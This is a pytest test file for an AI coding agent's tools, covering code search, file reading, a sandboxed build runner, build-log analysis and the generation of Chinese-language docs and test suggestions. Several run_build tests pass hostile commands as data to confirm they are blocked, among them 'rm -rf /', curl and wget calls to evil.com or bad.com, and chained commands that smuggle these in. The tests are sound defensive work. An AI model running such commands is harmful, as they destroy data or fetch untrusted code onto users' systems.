"""Tests for agent tools and tool registry."""

import pytest

from src.agent.tools import (
    ToolContext,
    ToolInfo,
    TOOL_REGISTRY,
    execute_tool,
    get_tool_descriptions,
    get_tool_names,
    get_tool_info,
)
from src.rag.embeddings import MockEmbeddingProvider
from src.rag.vector_store import InMemoryVectorStore
from src.rag.retriever import Retriever


def _make_context(with_retriever=True):
    """Build a ToolContext with or without a populated retriever."""
    provider = MockEmbeddingProvider(dimension=32)
    store = InMemoryVectorStore()
    retriever = Retriever(provider=provider, store=store, default_top_k=5)

    if with_retriever:
        from tests.test_qa import _make_chunk
        chunks = [
            _make_chunk(1, "cuda_fft", "CUDA FFT pipeline with cuFFT", tags=["CUDA", "cuFFT"]),
            _make_chunk(2, "udp_loop", "UDP receive loop with socket", language="c++",
                        file_path="src/net.cpp", tags=["Socket", "UDP"]),
            _make_chunk(3, "shm_init", "Shared memory init with semaphore",
                        language="c++", file_path="src/shm.cpp",
                        tags=["shared_memory", "semaphore"]),
        ]
        texts = [c["content"] for c in chunks]
        embeddings = provider.embed_batch(texts)
        store.add(chunks, embeddings)

    return ToolContext(retriever=retriever, project_root=".", config={})


# ---------------------------------------------------------------------------
# Tool registry
# ---------------------------------------------------------------------------

class TestToolRegistry:
    def test_all_tools_registered(self):
        names = get_tool_names()
        assert "search_code" in names
        assert "read_file" in names
        assert "run_build" in names
        assert "analyze_error" in names
        assert "analyze_build" in names
        assert "generate_doc" in names
        assert "test_suggest" in names
        assert len(names) == 7

    def test_get_tool_info_returns_toolinfo(self):
        info = get_tool_info("search_code")
        assert isinstance(info, ToolInfo)
        assert info.name == "search_code"
        assert len(info.description) > 0
        assert len(info.input_schema) > 0
        assert callable(info.fn)

    def test_get_tool_info_unknown_returns_none(self):
        assert get_tool_info("nonexistent") is None

    def test_descriptions_includes_all_tools(self):
        desc = get_tool_descriptions()
        for name in get_tool_names():
            assert name in desc

    def test_execute_unknown_tool_raises(self):
        ctx = _make_context()
        with pytest.raises(ValueError, match="Unknown tool"):
            execute_tool("no_such_tool", {}, ctx)


# ---------------------------------------------------------------------------
# search_code tool
# ---------------------------------------------------------------------------

class TestSearchCodeTool:
    def test_returns_results(self):
        ctx = _make_context()
        result = execute_tool("search_code", {"query": "CUDA FFT"}, ctx)
        assert result["result_count"] >= 1
        assert len(result["results"]) >= 1
        assert result["error"] is None

    def test_empty_query_returns_error(self):
        ctx = _make_context()
        result = execute_tool("search_code", {"query": ""}, ctx)
        assert result["error"] is not None

    def test_respects_top_k(self):
        ctx = _make_context()
        result = execute_tool("search_code", {"query": "code", "top_k": 1}, ctx)
        assert result["result_count"] <= 1

    def test_language_filter(self):
        ctx = _make_context()
        result = execute_tool("search_code", {"query": "code", "language": "cuda", "top_k": 10}, ctx)
        for r in result["results"]:
            assert r["language"] == "cuda"

    def test_symbol_type_filter(self):
        ctx = _make_context()
        result = execute_tool("search_code", {"query": "code", "symbol_type": "function", "top_k": 10}, ctx)
        for r in result["results"]:
            assert r["symbol_type"] == "function"

    def test_results_have_required_fields(self):
        ctx = _make_context()
        result = execute_tool("search_code", {"query": "CUDA"}, ctx)
        for r in result["results"]:
            assert "id" in r
            assert "file_path" in r
            assert "symbol_name" in r
            assert "content" in r
            assert "score" in r


# ---------------------------------------------------------------------------
# read_file tool
# ---------------------------------------------------------------------------

class TestReadFileTool:
    def test_reads_existing_file(self, tmp_path):
        file = tmp_path / "test.cpp"
        file.write_text("line1\nline2\nline3\n", encoding="utf-8")

        ctx = ToolContext(retriever=None, project_root=str(tmp_path))
        result = execute_tool("read_file", {"file_path": "test.cpp"}, ctx)
        assert result["error"] is None
        assert result["content"] == "line1\nline2\nline3\n"
        assert result["total_lines"] == 3

    def test_reads_line_range(self, tmp_path):
        file = tmp_path / "test.cu"
        lines = [f"line_{i}\n" for i in range(10)]
        file.write_text("".join(lines), encoding="utf-8")

        ctx = ToolContext(retriever=None, project_root=str(tmp_path))
        result = execute_tool("read_file", {"file_path": "test.cu", "start_line": 3, "end_line": 6}, ctx)
        assert result["error"] is None
        assert "line_2" in result["content"]  # 0-indexed line 2 = start_line 3
        assert result["start_line"] == 3
        assert result["end_line"] == 6

    def test_file_not_found(self, tmp_path):
        ctx = ToolContext(retriever=None, project_root=str(tmp_path))
        result = execute_tool("read_file", {"file_path": "nonexistent.cu"}, ctx)
        assert result["error"] is not None

    def test_path_outside_project_blocked(self, tmp_path):
        ctx = ToolContext(retriever=None, project_root=str(tmp_path))
        result = execute_tool("read_file", {"file_path": "../outside.txt"}, ctx)
        assert result["error"] is not None
        assert "Access denied" in result["error"] or "outside" in result["error"]


# ---------------------------------------------------------------------------
# run_build tool
# ---------------------------------------------------------------------------

class TestRunBuildTool:
    def test_allowed_command_succeeds(self, tmp_path):
        ctx = ToolContext(retriever=None, project_root=str(tmp_path))
        result = execute_tool("run_build", {"command": "python --version", "timeout": 10}, ctx)
        assert result["error"] is None
        assert result["returncode"] == 0

    def test_blocked_command_rm_rejected(self, tmp_path):
        ctx = ToolContext(retriever=None, project_root=str(tmp_path))
        result = execute_tool("run_build", {"command": "rm -rf /"}, ctx)
        assert result["error"] is not None
        assert "Blocked" in result["error"] or "rm" in result["error"].lower()

    def test_blocked_curl_rejected(self, tmp_path):
        ctx = ToolContext(retriever=None, project_root=str(tmp_path))
        result = execute_tool("run_build", {"command": "curl http://evil.com"}, ctx)
        assert result["error"] is not None

    def test_blocked_sudo_rejected(self, tmp_path):
        ctx = ToolContext(retriever=None, project_root=str(tmp_path))
        result = execute_tool("run_build", {"command": "sudo make install"}, ctx)
        assert result["error"] is not None

    def test_blocked_pip_install_rejected(self, tmp_path):
        ctx = ToolContext(retriever=None, project_root=str(tmp_path))
        result = execute_tool("run_build", {"command": "pip install requests"}, ctx)
        assert result["error"] is not None

    def test_blocked_chmod_rejected(self, tmp_path):
        ctx = ToolContext(retriever=None, project_root=str(tmp_path))
        result = execute_tool("run_build", {"command": "chmod 777 file.txt"}, ctx)
        assert result["error"] is not None

    def test_blocked_wget_rejected(self, tmp_path):
        ctx = ToolContext(retriever=None, project_root=str(tmp_path))
        result = execute_tool("run_build", {"command": "wget http://bad.com/script.sh"}, ctx)
        assert result["error"] is not None

    def test_blocked_ssh_rejected(self, tmp_path):
        ctx = ToolContext(retriever=None, project_root=str(tmp_path))
        result = execute_tool("run_build", {"command": "ssh user@host"}, ctx)
        assert result["error"] is not None

    def test_blocked_docker_rejected(self, tmp_path):
        ctx = ToolContext(retriever=None, project_root=str(tmp_path))
        result = execute_tool("run_build", {"command": "docker run alpine"}, ctx)
        assert result["error"] is not None

    def test_blocked_reboot_rejected(self, tmp_path):
        ctx = ToolContext(retriever=None, project_root=str(tmp_path))
        result = execute_tool("run_build", {"command": "reboot now"}, ctx)
        assert result["error"] is not None

    def test_chain_command_with_rm_blocked(self, tmp_path):
        """gcc ok file.c && rm -rf / should be blocked because of the rm part."""
        ctx = ToolContext(retriever=None, project_root=str(tmp_path))
        result = execute_tool("run_build", {"command": "gcc file.c && rm -rf /"}, ctx)
        assert result["error"] is not None

    def test_chain_command_with_curl_blocked(self, tmp_path):
        ctx = ToolContext(retriever=None, project_root=str(tmp_path))
        result = execute_tool("run_build", {"command": "make && curl evil.com"}, ctx)
        assert result["error"] is not None

    def test_output_redirect_blocked(self, tmp_path):
        ctx = ToolContext(retriever=None, project_root=str(tmp_path))
        result = execute_tool("run_build", {"command": "gcc file.c > output.txt"}, ctx)
        assert result["error"] is not None

    def test_unknown_command_rejected(self, tmp_path):
        ctx = ToolContext(retriever=None, project_root=str(tmp_path))
        result = execute_tool("run_build", {"command": "unknown_cmd_xyz"}, ctx)
        assert result["error"] is not None

    def test_empty_command(self, tmp_path):
        ctx = ToolContext(retriever=None, project_root=str(tmp_path))
        result = execute_tool("run_build", {"command": ""}, ctx)
        assert result["error"] is not None

    def test_gcc_version_runs(self, tmp_path):
        ctx = ToolContext(retriever=None, project_root=str(tmp_path))
        result = execute_tool("run_build", {"command": "gcc --version", "timeout": 10}, ctx)
        # gcc may not exist on this system; accept either success or error
        assert "command" in result

    def test_working_dir_outside_project_blocked(self, tmp_path):
        ctx = ToolContext(retriever=None, project_root=str(tmp_path))
        result = execute_tool(
            "run_build",
            {"command": "python --version", "timeout": 10, "working_dir": "../outside"},
            ctx,
        )
        assert result["error"] is not None

    def test_make_command_allowed(self, tmp_path):
        """make should be in the whitelist."""
        ctx = ToolContext(retriever=None, project_root=str(tmp_path))
        result = execute_tool("run_build", {"command": "make --version", "timeout": 10}, ctx)
        # make may not exist; check it wasn't security-blocked
        if result["error"] and "not in the allowed list" in result["error"]:
            pytest.fail(f"make should be whitelisted: {result['error']}")

    def test_cmake_command_allowed(self, tmp_path):
        """cmake should be in the whitelist."""
        ctx = ToolContext(retriever=None, project_root=str(tmp_path))
        result = execute_tool("run_build", {"command": "cmake --version", "timeout": 10}, ctx)
        if result["error"] and "not in the allowed list" in result["error"]:
            pytest.fail(f"cmake should be whitelisted: {result['error']}")

    def test_ninja_command_allowed(self, tmp_path):
        """ninja should be in the whitelist."""
        ctx = ToolContext(retriever=None, project_root=str(tmp_path))
        result = execute_tool("run_build", {"command": "ninja --version", "timeout": 10}, ctx)
        if result["error"] and "not in the allowed list" in result["error"]:
            pytest.fail(f"ninja should be whitelisted: {result['error']}")

    def test_nvcc_command_allowed(self, tmp_path):
        """nvcc should be in the whitelist."""
        ctx = ToolContext(retriever=None, project_root=str(tmp_path))
        result = execute_tool("run_build", {"command": "nvcc --version", "timeout": 10}, ctx)
        if result["error"] and "not in the allowed list" in result["error"]:
            pytest.fail(f"nvcc should be whitelisted: {result['error']}")

    def test_timeout_enforced(self, tmp_path):
        """A sleep command should time out."""
        ctx = ToolContext(retriever=None, project_root=str(tmp_path))
        result = execute_tool("run_build", {"command": "python -c \"import time; time.sleep(5)\"", "timeout": 1}, ctx)
        if result["error"]:
            assert "timed out" in result["error"].lower() or result.get("timed_out")


# ---------------------------------------------------------------------------
# analyze_error tool
# ---------------------------------------------------------------------------

class TestAnalyzeErrorTool:
    def test_parses_gcc_error(self):
        log = "src/main.cu:120:5: error: expected ';' before 'return'\n"
        result = execute_tool("analyze_error", {"build_log": log}, ToolContext())
        assert result["error_count"] >= 1
        assert result["errors"][0]["file_path"] == "src/main.cu"
        assert result["errors"][0]["line"] == 120
        assert result["errors"][0]["column"] == 5
        assert result["errors"][0]["severity"] == "error"

    def test_parses_linker_error(self):
        log = "undefined reference to `cufftPlan1d'"
        result = execute_tool("analyze_error", {"build_log": log}, ToolContext())
        assert result["error_count"] >= 1
        assert result["errors"][0]["error_type"] == "linker"

    def test_parses_cmake_error(self):
        log = "CMake Error at CMakeLists.txt:15 (add_executable):\n  Cannot find source file"
        result = execute_tool("analyze_error", {"build_log": log}, ToolContext())
        assert result["error_count"] >= 1
        assert result["errors"][0]["error_type"] == "cmake"
        assert "CMakeLists.txt" in result["errors"][0]["file_path"]

    def test_parses_multiple_errors(self):
        log = (
            "src/a.cu:10:3: error: 'x' was not declared in this scope\n"
            "src/b.cpp:20:5: error: expected '}' at end of input\n"
            "undefined reference to `some_function'"
        )
        result = execute_tool("analyze_error", {"build_log": log}, ToolContext())
        assert result["error_count"] >= 2

    def test_empty_log(self):
        result = execute_tool("analyze_error", {"build_log": ""}, ToolContext())
        assert result["error"] is not None

    def test_no_errors_found(self):
        log = "Build finished successfully. All tests passed."
        result = execute_tool("analyze_error", {"build_log": log}, ToolContext())
        assert result["error_count"] == 0
        assert "No recognized" in result["summary"]

    def test_parses_nvcc_warning(self):
        log = "src/kernel.cu:45:12: warning: variable 'tmp' set but not used"
        result = execute_tool("analyze_error", {"build_log": log}, ToolContext())
        assert result["error_count"] >= 1
        assert result["errors"][0]["severity"] == "warning"

    def test_summary_includes_error_types(self):
        log = "src/a.cu:10:3: error: something\nundefined reference to `foo'"
        result = execute_tool("analyze_error", {"build_log": log}, ToolContext())
        assert "compiler" in result["summary"] or "linker" in result["summary"]


# ---------------------------------------------------------------------------
# generate_doc tool
# ---------------------------------------------------------------------------

class TestGenerateDocTool:
    def _sample_chunks(self):
        return [
            {
                "file_path": "src/fft.cu",
                "symbol_name": "run_fft",
                "symbol_type": "function",
                "language": "cuda",
                "start_line": 10,
                "end_line": 30,
                "content": "void run_fft() {\n    cufftExecC2C(plan, d_data, d_data, CUFFT_FORWARD);\n}\n",
                "metadata": {"tags": ["CUDA", "cuFFT"]},
            },
            {
                "file_path": "src/fft.cu",
                "symbol_name": "init_fft",
                "symbol_type": "function",
                "language": "cuda",
                "start_line": 1,
                "end_line": 9,
                "content": "void init_fft(int N) {\n    cufftPlan1d(&plan, N, CUFFT_C2C, 1);\n}\n",
                "metadata": {"tags": ["CUDA"]},
            },
        ]

    def _class_chunks(self):
        return [
            {
                "file_path": "src/shm.h",
                "symbol_name": "SharedMemory",
                "symbol_type": "class",
                "language": "c++",
                "start_line": 10,
                "end_line": 50,
                "content": (
                    "class SharedMemory {\n"
                    "public:\n"
                    "    bool init(const char* name, size_t size);\n"
                    "    bool write(const void* data, size_t size);\n"
                    "    bool read(void* data, size_t size);\n"
                    "    void cleanup();\n"
                    "};\n"
                ),
                "metadata": {"tags": ["shared_memory", "semaphore"]},
            },
        ]

    # --- module type ---

    def test_generates_markdown(self):
        chunks = self._sample_chunks()
        result = execute_tool("generate_doc", {"target": "CUDA FFT 模块", "related_code": chunks}, ToolContext())
        assert result["error"] is None
        assert len(result["markdown"]) > 100

    def test_module_includes_responsibility(self):
        result = execute_tool("generate_doc", {"target": "Test", "related_code": self._sample_chunks()}, ToolContext())
        assert "## 模块职责" in result["markdown"]

    def test_module_includes_source_locations(self):
        result = execute_tool("generate_doc", {"target": "Test", "related_code": self._sample_chunks()}, ToolContext())
        assert "## 源码位置" in result["markdown"]
        assert "src/fft.cu" in result["markdown"]

    def test_module_includes_core_flow(self):
        result = execute_tool("generate_doc", {"target": "Test", "related_code": self._sample_chunks()}, ToolContext())
        assert "## 核心流程" in result["markdown"]

    def test_module_includes_key_functions(self):
        result = execute_tool("generate_doc", {"target": "Test", "related_code": self._sample_chunks()}, ToolContext())
        assert "## 关键函数" in result["markdown"]
        assert "run_fft" in result["markdown"]
        assert "init_fft" in result["markdown"]

    def test_module_includes_input_output(self):
        result = execute_tool("generate_doc", {"target": "Test", "related_code": self._sample_chunks()}, ToolContext())
        assert "## 输入输出" in result["markdown"]

    def test_module_includes_notes(self):
        result = execute_tool("generate_doc", {"target": "Test", "related_code": self._sample_chunks()}, ToolContext())
        assert "## 注意事项" in result["markdown"]

    def test_module_includes_code_blocks(self):
        result = execute_tool("generate_doc", {"target": "Test", "related_code": self._sample_chunks()}, ToolContext())
        assert "```cuda" in result["markdown"]
        assert "cufftExecC2C" in result["markdown"]

    def test_module_tags_in_output(self):
        result = execute_tool("generate_doc", {"target": "Test", "related_code": self._sample_chunks()}, ToolContext())
        assert "CUDA" in result["markdown"]
        assert "cuFFT" in result["markdown"]

    # --- api type ---

    def test_api_includes_interface_list(self):
        result = execute_tool("generate_doc", {
            "target": "SharedMemory",
            "related_code": self._class_chunks(),
            "doc_type": "api",
        }, ToolContext())
        assert "## 接口列表" in result["markdown"]
        assert "SharedMemory" in result["markdown"]

    def test_api_includes_params_section(self):
        result = execute_tool("generate_doc", {
            "target": "SharedMemory",
            "related_code": self._class_chunks(),
            "doc_type": "api",
        }, ToolContext())
        assert "## 参数说明" in result["markdown"]

    def test_api_includes_return_values(self):
        result = execute_tool("generate_doc", {
            "target": "SharedMemory",
            "related_code": self._class_chunks(),
            "doc_type": "api",
        }, ToolContext())
        assert "## 返回值" in result["markdown"]

    def test_api_includes_usage_example(self):
        result = execute_tool("generate_doc", {
            "target": "SharedMemory",
            "related_code": self._class_chunks(),
            "doc_type": "api",
        }, ToolContext())
        assert "## 使用示例" in result["markdown"]

    # --- readme type ---

    def test_readme_includes_overview(self):
        result = execute_tool("generate_doc", {
            "target": "CUDA Project",
            "related_code": self._sample_chunks(),
            "doc_type": "readme",
        }, ToolContext())
        assert "## 概述" in result["markdown"]

    def test_readme_includes_quickstart(self):
        result = execute_tool("generate_doc", {
            "target": "CUDA Project",
            "related_code": self._sample_chunks(),
            "doc_type": "readme",
        }, ToolContext())
        assert "## 快速开始" in result["markdown"]

    def test_readme_includes_dependencies(self):
        result = execute_tool("generate_doc", {
            "target": "CUDA Project",
            "related_code": self._sample_chunks(),
            "doc_type": "readme",
        }, ToolContext())
        assert "## 依赖" in result["markdown"]

    def test_readme_includes_build_instructions(self):
        result = execute_tool("generate_doc", {
            "target": "CUDA Project",
            "related_code": self._sample_chunks(),
            "doc_type": "readme",
        }, ToolContext())
        assert "## 构建说明" in result["markdown"]

    def test_readme_includes_file_structure(self):
        result = execute_tool("generate_doc", {
            "target": "CUDA Project",
            "related_code": self._sample_chunks(),
            "doc_type": "readme",
        }, ToolContext())
        assert "## 文件结构" in result["markdown"]

    # --- debug type ---

    def test_debug_includes_common_issues(self):
        result = execute_tool("generate_doc", {
            "target": "CUDA FFT",
            "related_code": self._sample_chunks(),
            "doc_type": "debug",
        }, ToolContext())
        assert "## 常见问题" in result["markdown"]

    def test_debug_includes_methods(self):
        result = execute_tool("generate_doc", {
            "target": "CUDA FFT",
            "related_code": self._sample_chunks(),
            "doc_type": "debug",
        }, ToolContext())
        assert "## 调试方法" in result["markdown"]

    def test_debug_includes_breakpoints(self):
        result = execute_tool("generate_doc", {
            "target": "CUDA FFT",
            "related_code": self._sample_chunks(),
            "doc_type": "debug",
        }, ToolContext())
        assert "## 关键断点位置" in result["markdown"]

    def test_debug_includes_logging(self):
        result = execute_tool("generate_doc", {
            "target": "CUDA FFT",
            "related_code": self._sample_chunks(),
            "doc_type": "debug",
        }, ToolContext())
        assert "## 日志输出" in result["markdown"]

    # --- edge cases ---

    def test_empty_chunks_produces_template(self):
        result = execute_tool("generate_doc", {"target": "Nothing", "related_code": []}, ToolContext())
        assert result["error"] is None
        assert "未找到" in result["markdown"]

    def test_doc_type_preserved_in_output(self):
        result = execute_tool("generate_doc", {
            "target": "T",
            "related_code": self._sample_chunks(),
            "doc_type": "api",
        }, ToolContext())
        assert result["doc_type"] == "api"

    def test_extract_signature_from_function(self):
        from src.tools.generate_doc import _extract_signature
        sig = _extract_signature("void run_fft(float* data, int N) {\n  // code\n}")
        assert "run_fft" in sig
        assert "data" in sig
        assert "N" in sig


# ---------------------------------------------------------------------------
# test_suggest tool (M12)
# ---------------------------------------------------------------------------

class TestTestSuggestTool:
    """Tests for the test_suggest tool."""

    def _sample_chunks(self):
        return [
            {
                "file_path": "src/fft.cu",
                "symbol_name": "run_fft",
                "symbol_type": "function",
                "language": "cuda",
                "start_line": 10,
                "end_line": 30,
                "content": "void run_fft(float* data, int N) {\n    cufftExecC2C(plan, d_data, d_data, CUFFT_FORWARD);\n}\n",
                "metadata": {"tags": ["CUDA", "cuFFT"]},
            },
            {
                "file_path": "src/shm.cpp",
                "symbol_name": "shm_init",
                "symbol_type": "function",
                "language": "c++",
                "start_line": 5,
                "end_line": 25,
                "content": "bool shm_init(const char* name, size_t size) {\n    int fd = shm_open(name, O_RDWR | O_CREAT, 0666);\n    void* ptr = mmap(NULL, size, PROT_READ | PROT_WRITE, MAP_SHARED, fd, 0);\n    return ptr != MAP_FAILED;\n}\n",
                "metadata": {"tags": ["shared_memory"]},
            },
        ]

    # --- basic tool execution ---

    def test_generates_markdown(self):
        chunks = self._sample_chunks()
        result = execute_tool("test_suggest", {"function_name": "run_fft", "related_code": chunks}, ToolContext())
        assert result["error"] is None
        assert len(result["markdown"]) > 200
        assert "run_fft" in result["markdown"]

    def test_empty_function_name(self):
        result = execute_tool("test_suggest", {"function_name": ""}, ToolContext())
        assert result["error"] is not None

    def test_function_not_found(self):
        result = execute_tool("test_suggest", {"function_name": "nonexistent_func", "related_code": []}, ToolContext())
        assert result["markdown"] is not None
        assert "未找到" in result["markdown"]

    # --- markdown sections ---

    def test_includes_signature_section(self):
        result = execute_tool("test_suggest", {"function_name": "run_fft", "related_code": self._sample_chunks()}, ToolContext())
        assert "## 函数签名" in result["markdown"]
        assert "```cpp" in result["markdown"]

    def test_includes_normal_case_tests(self):
        result = execute_tool("test_suggest", {"function_name": "run_fft", "related_code": self._sample_chunks()}, ToolContext())
        assert "## 正常路径测试" in result["markdown"]

    def test_includes_boundary_tests(self):
        result = execute_tool("test_suggest", {"function_name": "run_fft", "related_code": self._sample_chunks()}, ToolContext())
        assert "## 边界条件测试" in result["markdown"]

    def test_includes_error_path_tests(self):
        result = execute_tool("test_suggest", {"function_name": "run_fft", "related_code": self._sample_chunks()}, ToolContext())
        assert "## 异常路径测试" in result["markdown"]

    def test_includes_test_framework(self):
        result = execute_tool("test_suggest", {"function_name": "run_fft", "related_code": self._sample_chunks()}, ToolContext())
        assert "## 测试框架建议" in result["markdown"]
        assert "gtest" in result["markdown"].lower()

    def test_includes_disclaimer(self):
        result = execute_tool("test_suggest", {"function_name": "run_fft", "related_code": self._sample_chunks()}, ToolContext())
        assert "AI Coding Agent" in result["markdown"]

    # --- boundary tests content ---

    def test_int_param_boundary(self):
        result = execute_tool("test_suggest", {"function_name": "run_fft", "related_code": self._sample_chunks()}, ToolContext())
        assert "N" in result["markdown"]
        assert "INT_MIN" in result["markdown"] or "INT_MAX" in result["markdown"]

    def test_float_param_boundary(self):
        chunks = [{
            "file_path": "src/math.cpp",
            "symbol_name": "compute",
            "symbol_type": "function",
            "language": "c++",
            "start_line": 1,
            "end_line": 5,
            "content": "float compute(float value) { return value * 2.0f; }\n",
            "metadata": {"tags": []},
        }]
        result = execute_tool("test_suggest", {"function_name": "compute", "related_code": chunks}, ToolContext())
        assert "NaN" in result["markdown"] or "INFINITY" in result["markdown"]

    def test_pointer_param_null_check(self):
        chunks = [{
            "file_path": "src/fft.cu",
            "symbol_name": "run_fft",
            "symbol_type": "function",
            "language": "cuda",
            "start_line": 10,
            "end_line": 30,
            "content": "void run_fft(float* data, int N) {}\n",
            "metadata": {"tags": ["CUDA"]},
        }]
        result = execute_tool("test_suggest", {"function_name": "run_fft", "related_code": chunks}, ToolContext())
        assert "nullptr" in result["markdown"]

    def test_size_t_boundary(self):
        chunks = [{
            "file_path": "src/buf.cpp",
            "symbol_name": "allocate",
            "symbol_type": "function",
            "language": "c++",
            "start_line": 1,
            "end_line": 5,
            "content": "void* allocate(size_t bytes) { return malloc(bytes); }\n",
            "metadata": {"tags": []},
        }]
        result = execute_tool("test_suggest", {"function_name": "allocate", "related_code": chunks}, ToolContext())
        assert "SIZE_MAX" in result["markdown"] or "0" in result["markdown"]

    # --- error path tests ---

    def test_error_path_null_pointer(self):
        result = execute_tool("test_suggest", {"function_name": "run_fft", "related_code": self._sample_chunks()}, ToolContext())
        assert "nullptr" in result["markdown"]
        assert "空指针" in result["markdown"]

    def test_error_path_no_params(self):
        chunks = [{
            "file_path": "src/util.cpp",
            "symbol_name": "cleanup",
            "symbol_type": "function",
            "language": "c++",
            "start_line": 1,
            "end_line": 3,
            "content": "void cleanup() {}\n",
            "metadata": {"tags": []},
        }]
        result = execute_tool("test_suggest", {"function_name": "cleanup", "related_code": chunks}, ToolContext())
        assert "参数验证" in result["markdown"] or "状态异常" in result["markdown"]

    # --- concurrency tests ---

    def test_concurrency_section_appears_when_relevant(self):
        result = execute_tool("test_suggest", {"function_name": "shm_init", "related_code": self._sample_chunks()}, ToolContext())
        assert "## 并发与资源释放测试" in result["markdown"]

    def test_no_concurrency_section_when_not_relevant(self):
        chunks = [{
            "file_path": "src/pure.cpp",
            "symbol_name": "add",
            "symbol_type": "function",
            "language": "c++",
            "start_line": 1,
            "end_line": 3,
            "content": "int add(int a, int b) { return a + b; }\n",
            "metadata": {"tags": []},
        }]
        result = execute_tool("test_suggest", {"function_name": "add", "related_code": chunks}, ToolContext())
        assert "## 并发与资源释放测试" not in result["markdown"]

    # --- test framework skeleton ---

    def test_framework_includes_setup_teardown(self):
        result = execute_tool("test_suggest", {"function_name": "run_fft", "related_code": self._sample_chunks()}, ToolContext())
        assert "SetUp" in result["markdown"]
        assert "TearDown" in result["markdown"]

    def test_framework_includes_test_case(self):
        result = execute_tool("test_suggest", {"function_name": "run_fft", "related_code": self._sample_chunks()}, ToolContext())
        assert "TEST_F" in result["markdown"]
        assert "NormalCase" in result["markdown"]

    def test_framework_null_pointer_test_for_ptr_params(self):
        result = execute_tool("test_suggest", {"function_name": "run_fft", "related_code": self._sample_chunks()}, ToolContext())
        assert "NullPointerSafety" in result["markdown"]

    # --- source location ---

    def test_includes_source_location(self):
        result = execute_tool("test_suggest", {"function_name": "run_fft", "related_code": self._sample_chunks()}, ToolContext())
        assert "src/fft.cu" in result["markdown"]

    # --- tool via execute_tool with retriever ---

    def test_via_execute_tool_with_retriever(self):
        ctx = _make_context()
        result = execute_tool("test_suggest", {"function_name": "cuda_fft"}, ctx)
        # Should produce results even with mock embeddings
        assert result["function_name"] == "cuda_fft"
        assert len(result["markdown"]) > 100
        assert "cuda_fft" in result["markdown"]
        assert "测试建议" in result["markdown"]

    # --- integration: search → test_suggest ---

    def test_search_then_test_suggest(self, tmp_path):
        src_dir = tmp_path / "proj3"
        src_dir.mkdir()
        (src_dir / "fft.cu").write_text(
            "void run_fft(float* data, int N) { /* CUDA FFT */ }\n", encoding="utf-8"
        )

        from src.rag.retriever import build_index
        config = {
            "embedding": {"provider": "mock", "dimension": 32},
            "vector_store": {"type": "memory"},
        }
        provider = MockEmbeddingProvider(dimension=32)
        store = InMemoryVectorStore()
        build_index(str(src_dir), config, provider=provider, store=store)
        retriever = Retriever(provider=provider, store=store)

        ctx = ToolContext(retriever=retriever, project_root=str(src_dir))

        result1 = execute_tool("search_code", {"query": "run_fft"}, ctx)
        result2 = execute_tool("test_suggest", {
            "function_name": "run_fft",
            "related_code": result1["results"],
        }, ctx)
        assert result2["error"] is None
        assert "run_fft" in result2["markdown"]
        # With mock embeddings we may get template output; verify structure exists
        assert "## " in result2["markdown"]


# ---------------------------------------------------------------------------
# Tool integration
# ---------------------------------------------------------------------------

class TestToolIntegration:
    """Test tools working together: search → read → doc."""

    def test_search_then_read_file(self, tmp_path):
        import json

        # Create a real file in a temp project
        src_dir = tmp_path / "proj"
        src_dir.mkdir()
        (src_dir / "main.cu").write_text(
            "void kernel() {}\nvoid host() {}\n", encoding="utf-8"
        )

        # Build index
        from src.rag.retriever import build_index
        config = {
            "embedding": {"provider": "mock", "dimension": 32},
            "vector_store": {"type": "memory"},
        }
        provider = MockEmbeddingProvider(dimension=32)
        store = InMemoryVectorStore()
        build_index(str(src_dir), config, provider=provider, store=store)
        retriever = Retriever(provider=provider, store=store)

        ctx = ToolContext(retriever=retriever, project_root=str(src_dir))

        # Step 1: search
        result1 = execute_tool("search_code", {"query": "kernel function"}, ctx)
        assert result1["result_count"] >= 1

        # Step 2: read the found file
        file_path = result1["results"][0]["file_path"]
        result2 = execute_tool("read_file", {"file_path": file_path}, ctx)
        assert result2["error"] is None
        assert "kernel" in result2["content"]

    def test_search_then_generate_doc(self, tmp_path):
        src_dir = tmp_path / "proj2"
        src_dir.mkdir()
        (src_dir / "fft.cu").write_text(
            "void run_fft() { /* CUDA FFT */ }\n", encoding="utf-8"
        )

        from src.rag.retriever import build_index
        config = {
            "embedding": {"provider": "mock", "dimension": 32},
            "vector_store": {"type": "memory"},
        }
        provider = MockEmbeddingProvider(dimension=32)
        store = InMemoryVectorStore()
        build_index(str(src_dir), config, provider=provider, store=store)
        retriever = Retriever(provider=provider, store=store)

        ctx = ToolContext(retriever=retriever, project_root=str(src_dir))

        # Search
        result1 = execute_tool("search_code", {"query": "FFT"}, ctx)
        # Generate doc from results
        result2 = execute_tool("generate_doc", {
            "target": "FFT 模块",
            "related_code": result1["results"],
        }, ctx)
        assert result2["error"] is None
        assert "FFT" in result2["markdown"]


# ---------------------------------------------------------------------------
# analyze_build tool (M10 — compile error analysis with context)
# ---------------------------------------------------------------------------

class TestAnalyzeBuildTool:
    """Tests for the analyze_build tool (deep error analysis)."""

    def test_analyzes_compiler_error_with_causes(self):
        log = "src/main.cu:120:5: error: expected ';' before 'return'\n"
        result = execute_tool("analyze_build", {"build_log": log}, ToolContext())
        assert result["error_count"] >= 1
        assert result["formatted"] is not None
        assert "错误类型" in result["formatted"]

    def test_analyzes_linker_error_with_suggestions(self):
        log = "undefined reference to `cufftPlan1d'\n"
        result = execute_tool("analyze_build", {"build_log": log}, ToolContext())
        assert result["error_count"] >= 1
        assert len(result["entries"]) >= 1
        assert result["entries"][0]["possible_causes"]

    def test_formatted_includes_all_sections(self):
        log = "src/a.cu:10:3: error: 'x' was not declared in this scope\n"
        result = execute_tool("analyze_build", {"build_log": log}, ToolContext())
        formatted = result["formatted"]
        assert "错误类型" in formatted
        assert "可能原因" in formatted
        assert "建议修改方式" in formatted
        assert "风险等级" in formatted
        assert "是否需要查看相关源码" in formatted

    def test_empty_log_returns_error(self):
        result = execute_tool("analyze_build", {"build_log": ""}, ToolContext())
        assert result["error"] is not None

    def test_no_errors_found(self):
        log = "[100%] Build complete."
        result = execute_tool("analyze_build", {"build_log": log}, ToolContext())
        assert result["error_count"] == 0
        assert result["error"] is None

    def test_risk_level_is_set(self):
        log = "src/kernel.cu:50:5: error: CUDA kernel launch failed\n"
        result = execute_tool("analyze_build", {"build_log": log}, ToolContext())
        assert result["entries"][0]["risk_level"] in ("low", "medium", "high")

    def test_needs_more_context_flag(self):
        log = "src/unknown.cu:42:3: error: something went wrong here\n"
        result = execute_tool("analyze_build", {"build_log": log}, ToolContext())
        # Should be True or False, must exist
        assert isinstance(result["entries"][0]["needs_more_context"], bool)

    def test_cmake_error_analyzed(self):
        log = "CMake Error at CMakeLists.txt:15 (add_executable):\n  Cannot find source file\n"
